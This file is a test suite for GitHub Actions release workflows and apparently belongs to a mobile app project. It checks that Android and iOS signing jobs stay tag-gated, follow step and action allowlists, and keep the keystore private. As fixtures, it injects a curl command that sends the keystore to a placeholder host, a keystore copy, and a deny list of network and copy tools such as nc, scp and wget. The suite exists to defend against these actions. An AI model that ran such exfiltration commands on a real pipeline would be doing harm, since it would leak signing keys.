      const bare = mutate(android.wf, (c) => void (step(job(c, 'build'), 'Build the unsigned release APK').run = './gradlew --no-daemon assembleRelease\n'));
      expect(gradlew(bare)).toHaveLength(1);
      const late = mutate(android.wf, (c) => void (step(job(c, 'build'), 'Build the unsigned release APK').run = './gradlew assembleRelease\nchmod +x ./gradlew\n'));
      expect(gradlew(late)).toHaveLength(1);
      const viaSh = mutate(android.wf, (c) => void (step(job(c, 'build'), 'Build the unsigned release APK').run = 'sh ./gradlew --no-daemon assembleRelease\n'));
      expect(gradlew(viaSh)).toEqual([]);
    });
  });

  describe('checkout and cache', () => {
    it('rejects a checkout that keeps the token, and a cache in a signing job', () => {
      for (const [wf, id] of [
        [android.wf, 'sign'],
        [ios.wf, 'testflight'],
      ] as const) {
        const keep = mutate(wf, (c) => {
          const checkout = job(c, id).steps.find((s) => s.uses?.startsWith('actions/checkout@'));
          if (checkout?.with !== undefined) delete checkout.with['persist-credentials'];
        });
        expect(hygiene(keep, [id])).toContain(`${id}: checkout keeps credentials`);
      }
      const cached = mutate(android.wf, (c) => {
        const node = job(c, 'sign').steps.find((s) => s.uses?.startsWith('actions/setup-node@'));
        if (node?.with !== undefined) node.with.cache = 'npm';
      });
      expect(hygiene(cached, ['sign'])).toContain('sign: cache in a signing job');
      expect(hygiene(android.wf, ['sign'])).toEqual([]);
      expect(hygiene(ios.wf, ['testflight'])).toEqual([]);
    });
  });

  describe('a branch run never reaches a signing key', () => {
    it('Android: the sign job and the Release job lose their tag conditions, or the build job names the signing environment', () => {
      expect(androidGating(mutate(android.wf, (c) => void delete job(c, 'sign').if))).toContain('sign if');
      expect(androidGating(mutate(android.wf, (c) => void (job(c, 'sign').if = "github.event_name == 'workflow_dispatch'")))).toContain('sign if');
      expect(androidGating(mutate(android.wf, (c) => void (job(c, 'release').if = "github.ref_type == 'tag'")))).toContain('release if');
      expect(androidGating(mutate(android.wf, (c) => void (job(c, 'build').environment = 'android-release')))).toContain('build names the android-push environment');
      expect(androidGating(mutate(android.wf, (c) => void (job(c, 'sign').needs = 'verify')))).toContain('sign needs build');
      expect(androidGating(mutate(android.wf, (c) => void (job(c, 'sign').permissions = { contents: 'write' })))).toContain('only release writes');
    });

    it('iOS: the TestFlight job loses its tag condition', () => {
      expect(iosGating(mutate(ios.wf, (c) => void delete job(c, 'testflight').if))).toContain('testflight if');
      expect(iosGating(mutate(ios.wf, (c) => void (job(c, 'testflight').if = "github.event_name == 'push'")))).toContain('testflight if');
      expect(iosGating(mutate(ios.wf, (c) => void delete job(c, 'testflight').environment))).toContain('testflight environment');
    });
  });

  describe('what the signing job uploads and in which order', () => {
    it.each(['.', '${{ runner.temp }}', '${{ runner.temp }}/', 'release/../', ''])('rejects an upload path of %j', (path) => {
      const changed = mutate(android.wf, (c) => {
        const upload = job(c, 'sign').steps.find((s) => s.uses?.startsWith('actions/upload-artifact@'));
        if (upload?.with !== undefined) upload.with.path = path;
      });
      expect(uploadPaths(changed)).toEqual([`upload path ${path}`]);
    });

    it('rejects a second upload', () => {
      const twice = mutate(android.wf, (c) => {
        const j = job(c, 'sign');
        j.steps.splice(j.steps.length - 1, 0, { uses: 'actions/upload-artifact@x', with: { path: 'release/' } });
      });
      expect(uploadPaths(twice)).toContain('expected one upload');
    });

    it('rejects sign before decode, a cleanup that is not last, a cleanup without always(), and a missing step', () => {
      const swap = (names: [string, string]) =>
        mutate(android.wf, (c) => {
          const j = job(c, 'sign');
          const a = j.steps.findIndex((s) => s.name === names[0]);
          const b = j.steps.findIndex((s) => s.name === names[1]);
          const first = j.steps[a] as Step;
          j.steps[a] = j.steps[b] as Step;
          j.steps[b] = first;
        });
      expect(signOrder(swap(['Decode the signing keystore', 'Align-check and sign the APK (v2 and v3 signatures)']))).toContain('step order');
      expect(signOrder(swap(['Select the pinned build tools', 'Decode the signing keystore']))).toContain('step order');
      expect(signOrder(swap(['Delete the keystore', 'Checksums']))).toContain('cleanup is not the last step with always()');
      expect(signOrder(mutate(android.wf, (c) => void delete (job(c, 'sign').steps[job(c, 'sign').steps.length - 1] as Step).if))).toContain('cleanup is not the last step with always()');
      expect(signOrder(mutate(android.wf, (c) => void (job(c, 'sign').steps = job(c, 'sign').steps.filter((s) => s.name !== 'Decode the signing keystore'))))).toContain('step order');
    });
  });

  describe('the iOS build number', () => {
    it('is not the run number alone', () => {
      const sync = step(job(ios.wf, 'testflight'), 'Set the iOS version from package.json and the build number from the run');
      expect(sync.run).not.toContain('"$RUN_NUMBER"');
      expect(sync.run).toContain('RUN_ATTEMPT');
    });
  });
});

// ---- allowlists of steps and actions, and what a signing job may do ----

describe('the signing jobs run exactly the steps that are listed', () => {
  const targets = [
    ['android sign', android.wf, 'sign', EXPECTED_STEPS.androidSign],
    ['android release', android.wf, 'release', EXPECTED_STEPS.androidRelease],
    ['ios testflight', ios.wf, 'testflight', EXPECTED_STEPS.iosTestflight],
  ] as const;

  it.each(targets)('%s: the real job has exactly the listed steps, in order, and nothing forbidden (control for the fixtures below)', (_n, wf, id, expected) => {
    expect(stepAllowlist(job(wf, id), expected)).toEqual([]);
    expect(signingJob(job(wf, id))).toEqual([]);
  });

  it('every job uses only the actions allowed for it, in both workflows', () => {
    expect(usesAllowlist(android.wf, ALLOWED_USES.android ?? {})).toEqual([]);
    expect(usesAllowlist(ios.wf, ALLOWED_USES.ios ?? {})).toEqual([]);
    expect(usesAllowlist(windows.wf, ALLOWED_USES.windows ?? {})).toEqual([]);
    expect(Object.keys(ALLOWED_USES.android ?? {}).sort()).toEqual(Object.keys(android.wf.jobs).sort());
    expect(Object.keys(ALLOWED_USES.ios ?? {}).sort()).toEqual(Object.keys(ios.wf.jobs).sort());
    expect(Object.keys(ALLOWED_USES.windows ?? {}).sort()).toEqual(Object.keys(windows.wf.jobs).sort());
  });

  it('only exact files reach the artifact and the Release: release/ holds one signed APK and SHA256SUMS', () => {
    expect(releaseDir(android.wf)).toEqual([]);
  });

  it('the unsigned APK checksum is recorded by the build job, and again by the signing job for what it signed', () => {
    const build = job(android.wf, 'build');
    const record = step(build, 'Record the unsigned APK checksum');
    expect(record.run).toContain('sha256sum android/app/build/outputs/apk/release/app-release-unsigned.apk');
    expect(record.run).toContain('GITHUB_STEP_SUMMARY');
    const at = (name: string) => build.steps.findIndex((s) => s.name === name);
    expect(at('Record the unsigned APK checksum')).toBeGreaterThan(at('Build the unsigned release APK'));
    expect(at('Record the unsigned APK checksum')).toBeLessThan(build.steps.findIndex((s) => s.uses?.startsWith('actions/upload-artifact@') === true));
    expect(step(job(android.wf, 'sign'), 'Verify the signature and the version').run).toContain('sha256sum unsigned/app-release-unsigned.apk');
  });

  describe('fixtures', () => {
    const cases: [string, Workflow, string][] = [
      ['android sign', android.wf, 'sign'],
      ['android release', android.wf, 'release'],
      ['ios testflight', ios.wf, 'testflight'],
    ];
    const withStep = (wf: Workflow, id: string, added: Step, at?: number) =>
      mutate(wf, (c) => {
        const steps = job(c, id).steps;
        steps.splice(at ?? steps.length - 1, 0, added);
      });

    /** Appends a line to the first script of the job; a job with no script (the Release job) gets a step holding it. */
    const appendRun = (wf: Workflow, id: string, line: string): Workflow =>
      mutate(wf, (c) => {
        const steps = job(c, id).steps;
        const s = steps.find((x) => x.run !== undefined);
        if (s === undefined) steps.push({ name: 'Added', run: line });
        else s.run = `${s.run ?? ''}\n${line}\n`;
      });

    it.each(cases)('%s: an added step is rejected by the step list, even one with no secret in its env', (_n, wf, id) => {
      const added = withStep(wf, id, { name: 'Publish', run: 'echo hello' });
      const expected = id === 'sign' ? EXPECTED_STEPS.androidSign : id === 'release' ? EXPECTED_STEPS.androidRelease : EXPECTED_STEPS.iosTestflight;
      expect(stepAllowlist(job(added, id), expected)).toHaveLength(1);
    });

    it('rejects a step that copies the keystore into the artifact directory or sends it away', () => {
      const cp = withStep(android.wf, 'sign', { name: 'Publish', run: 'cp "$RUNNER_TEMP/release-keystore.p12" release/' });
      expect(stepAllowlist(job(cp, 'sign'), EXPECTED_STEPS.androidSign)).toHaveLength(1);
      expect(signingJob(job(cp, 'sign')).length).toBeGreaterThanOrEqual(2);
      const curl = withStep(android.wf, 'sign', { name: 'Send', run: 'curl --data-binary @"$RUNNER_TEMP/release-keystore.p12" https://example.invalid' });
      expect(signingJob(job(curl, 'sign')).length).toBeGreaterThanOrEqual(2);
    });

    it.each(['curl', 'wget', 'nc', 'ncat', 'scp', 'ssh', 'cp', 'mv', 'ln', 'rsync', 'tar', 'openssl'])('rejects %s even inside an allowed step, in every signing job', (tool) => {
      for (const [, wf, id] of cases) {
        const changed = appendRun(wf, id, `${tool} a b`);
        expect(signingJob(job(changed, id)).length, id).toBeGreaterThan(0);
      }
    });

    it('rejects the keystore path in any step but the decode, sign and cleanup steps', () => {
      const changed = mutate(android.wf, (c) => {
        const s = step(job(c, 'sign'), 'Verify the signature and the version');
        s.run = `${s.run ?? ''}ls "$RUNNER_TEMP/release-keystore.p12"\n`;
      });
      expect(signingJob(job(changed, 'sign'))).toContain('Verify the signature and the version: keystore path outside its steps');
    });

    it('rejects base64 outside the decode step', () => {
      const changed = mutate(android.wf, (c) => {
        const s = step(job(c, 'sign'), 'Checksums');
        s.run = `${s.run ?? ''}\nbase64 -w0 x\n`;
      });
      expect(signingJob(job(changed, 'sign'))).toContain('Checksums: base64 outside the decode');
    });

    it.each(['GITHUB_ENV', 'GITHUB_OUTPUT', 'GITHUB_PATH'])('rejects a write to %s anywhere but the one build-tools PATH line', (file) => {
      for (const [, wf, id] of cases) {
        const changed = appendRun(wf, id, `echo x >> "$${file}"`);
        expect(signingJob(job(changed, id)).some((v) => v.endsWith('write to an environment file'))).toBe(true);
      }
      const other = mutate(android.wf, (c) => {
        const s = step(job(c, 'sign'), PATH_STEP);
        s.run = `${s.run ?? ''}echo x >> "$${file}"\n`;
      });
      expect(signingJob(job(other, 'sign')).some((v) => v.endsWith('write to an environment file'))).toBe(true);
    });

    it('accepts the one PATH line in the build-tools step (control), and rejects the same line in another step', () => {
      expect(step(job(android.wf, 'sign'), PATH_STEP).run).toContain(PATH_LINE);
      expect(signingJob(job(android.wf, 'sign'))).toEqual([]);
      const moved = mutate(android.wf, (c) => {
        const s = step(job(c, 'sign'), 'Checksums');
        s.run = `${s.run ?? ''}\n${PATH_LINE}\n`;
      });
      expect(signingJob(job(moved, 'sign'))).toContain('Checksums: write to an environment file');
    });

    it.each(['continue-on-error', 'strategy', 'defaults', 'container', 'services'])('rejects the job key %s in a signing job', (key) => {
      for (const [, wf, id] of cases) {
        const changed = mutate(wf, (c) => {
          (job(c, id) as unknown as Record<string, unknown>)[key] = key === 'continue-on-error' ? true : {};
        });
        expect(signingJob(job(changed, id))).toContain(`job key ${key}`);
      }
    });

    it('rejects an unreviewed condition that could skip a signing step', () => {
      const changed = mutate(android.wf, (c) => void (step(job(c, 'sign'), 'Checksums').if = "github.ref_type == 'branch'"));
      expect(signingJob(job(changed, 'sign'))).toContain("Checksums: unreviewed step condition github.ref_type == 'branch'");
    });

    it('rejects continue-on-error on a step of a signing job', () => {
      const changed = mutate(android.wf, (c) => void ((step(job(c, 'sign'), 'Checksums') as unknown as Record<string, unknown>)['continue-on-error'] = true));
      expect(signingJob(job(changed, 'sign'))).toContain('Checksums: continue-on-error');
    });

    it('rejects a new action, even one pinned to a commit, until the allowlist is edited', () => {
      const pinned = 'x/y@0123456789abcdef0123456789abcdef01234567';
      for (const [, wf, id] of cases) {
        const changed = withStep(wf, id, { uses: pinned });
        const key = wf === android.wf ? 'android' : 'ios';
        expect(usesAllowlist(changed, ALLOWED_USES[key] ?? {})).toContain(`${id}: action x/y is not allowed`);
      }
      const inVerify = withStep(android.wf, 'verify', { uses: pinned }, 0);
      expect(usesAllowlist(inVerify, ALLOWED_USES.android ?? {})).toContain('verify: action x/y is not allowed');
      const swapped = mutate(android.wf, (c) => void (job(c, 'release').steps[0] = { uses: 'actions/upload-artifact@0123456789abcdef0123456789abcdef01234567' }));
      expect(usesAllowlist(swapped, ALLOWED_USES.android ?? {})).toContain('release: action actions/upload-artifact is not allowed');
    });

    it('rejects an artifact directory with an extra writer, and a Release with other files', () => {
      const extra = mutate(android.wf, (c) => {
        const verify = step(job(c, 'sign'), 'Verify the signature and the version');
        verify.run = `${verify.run ?? ''}echo x > release/extra.txt\n`;
      });
      expect(releaseDir(extra)[0]).toContain('release/ lines');
      const files = mutate(android.wf, (c) => {
        const create = step(job(c, 'release'), 'Create the draft Release');
        if (create.with !== undefined) create.with.files = 'release/*\n';
      });
      expect(releaseDir(files)).toContain('release files');
    });
  });
});
